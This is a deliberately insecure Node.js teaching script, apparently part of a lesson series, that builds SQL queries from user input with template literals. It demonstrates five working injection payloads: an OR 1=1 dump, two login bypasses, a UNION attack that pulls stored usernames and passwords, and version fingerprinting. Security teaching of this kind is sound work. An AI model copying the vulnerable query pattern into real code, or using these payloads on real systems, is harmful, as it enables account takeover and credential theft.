/**
 * 02_vulnerable.js - THE VULNERABLE APP
 * Run: node 02_vulnerable.js
 *
 * !!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!
 *   WARNING: DELIBERATELY INSECURE CODE. For learning only.
 *   NEVER write code like this in a real application.
 * !!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!
 */
const { DatabaseSync } = require('node:sqlite');
const db = new DatabaseSync('nyondo_stock.db');

// ── VULNERABLE FUNCTIONS ──────────────────────────────────────

function searchProduct(name) {
  // VULNERABLE: template literal builds SQL from user input
  const query = `SELECT id, name, cost_price, sell_price, stock FROM products WHERE name LIKE '%${name}%'`;
  console.log(`\n  [QUERY] ${query}`);
  try {
    const rows = db.prepare(query).all();
    console.log(`  [ROWS RETURNED] ${rows.length}`);
    rows.forEach(r => {
      const cost = typeof r.cost_price === 'number' ? r.cost_price.toLocaleString() : r.cost_price;
      const sell = typeof r.sell_price === 'number' ? r.sell_price.toLocaleString() : r.sell_price;
      console.log(`    -> ${String(r.name).padEnd(22)} cost=${String(cost).padStart(8)}  sell=${String(sell).padStart(8)}`);
    });
    return rows;
  } catch (err) {
    console.log(`  [DB ERROR] ${err.message}`);
    return [];
  }
}

function login(username, password) {
  // VULNERABLE: template literal for login - password check can be removed
  const query = `SELECT id, username, role FROM users WHERE username='${username}' AND password='${password}'`;
  console.log(`\n  [QUERY] ${query}`);
  try {
    const row = db.prepare(query).get();
    if (row) {
      console.log(`  [LOGIN SUCCESS] Logged in as: ${row.username} | role: ${row.role}`);
    } else {
      console.log('  [LOGIN FAILED] No user found.');
    }
    return row;
  } catch (err) {
    console.log(`  [DB ERROR] ${err.message}`);
    return null;
  }
}

// ── NORMAL USE ────────────────────────────────────────────────

console.log('='.repeat(60));
console.log('  PART 1: NORMAL USE');
console.log('='.repeat(60));

console.log("\n>> Searching for 'cement' (normal input):");
searchProduct('cement');

console.log('\n>> Logging in as fatuma with correct password:');
login('fatuma', 'pass456');

console.log('\n>> Logging in with wrong password:');
login('fatuma', 'wrongpassword');

// ── ATTACKS ───────────────────────────────────────────────────

console.log();
console.log('='.repeat(60));
console.log('  PART 2: SQL INJECTION ATTACKS');
console.log('  Watch the [QUERY] line carefully for each attack.');
console.log('  Notice how the input changes the SQL command itself.');
console.log('='.repeat(60));

console.log();
console.log('-'.repeat(60));
console.log("ATTACK 1: Dump all products with OR 1=1");
console.log("  Payload: ' OR 1=1--");
console.log("  Expected (safe app): 0 results");
console.log("  What actually happens:");
searchProduct("' OR 1=1--");
console.log("  WHY: The ' closes the string early.");
console.log("       OR 1=1 is always TRUE - every row passes the WHERE clause.");
console.log("       -- comments out everything after, including the closing quote.");

console.log();
console.log('-'.repeat(60));
console.log("ATTACK 2: Login bypass with comment-out attack");
console.log("  Payload username: admin'--   password: anything_at_all");
console.log("  Expected (safe app): login failed (wrong password)");
console.log("  What actually happens:");
login("admin'--", "anything_at_all");
console.log("  WHY: The ' closes the username string.");
console.log("       -- comments out the rest of the query.");
console.log("       The AND password=... check is completely removed.");
console.log("       Logged in as admin with NO valid password.");

console.log();
console.log('-'.repeat(60));
console.log("ATTACK 3: Always-true login");
console.log("  Payload username: ' OR '1'='1   password: ' OR '1'='1");
console.log("  Expected (safe app): login failed");
console.log("  What actually happens:");
login("' OR '1'='1", "' OR '1'='1");
console.log("  WHY: OR '1'='1' is always TRUE.");
console.log("       Returns the first user in the database (admin).");
console.log("       Attacker is now logged in as admin.");

console.log();
console.log('-'.repeat(60));
console.log("ATTACK 4: UNION attack - steal user data through the PRODUCT search");
console.log("  Payload: ' UNION SELECT id, username, password, role, 0 FROM users--");
console.log("  Expected (safe app): 0 results");
console.log("  What actually happens:");
searchProduct("' UNION SELECT id, username, password, role, 0 FROM users--");
console.log("  WHY: UNION joins a second SELECT onto the first.");
console.log("       The product search now ALSO returns the USERS table.");
console.log("       Every username, password, and role is now visible.");
console.log("       Attacker did this through a product search box.");

console.log();
console.log('-'.repeat(60));
console.log("ATTACK 5 (BONUS): Database fingerprinting");
console.log("  Payload: ' UNION SELECT 1, sqlite_version(), 'x', 'x', 0--");
console.log("  What actually happens:");
searchProduct("' UNION SELECT 1, sqlite_version(), 'x', 'x', 0--");
console.log("  WHY: Returns the SQLite version string.");
console.log("       Attacker now knows what database engine to target.");

console.log();
console.log('='.repeat(60));
console.log('  SUMMARY');
console.log('='.repeat(60));
console.log();
console.log('  Every attack worked because of ONE mistake:');
console.log('  The developer built SQL queries using template literals:');
console.log("  `SELECT * FROM products WHERE name LIKE '%${name}%'`");
console.log();
console.log('  The attacker controlled the value of name.');
console.log('  That gave them control over the SQL command itself.');
console.log();
console.log("  Next: run 'node 03_secure.js' to see the fix.");
db.close();
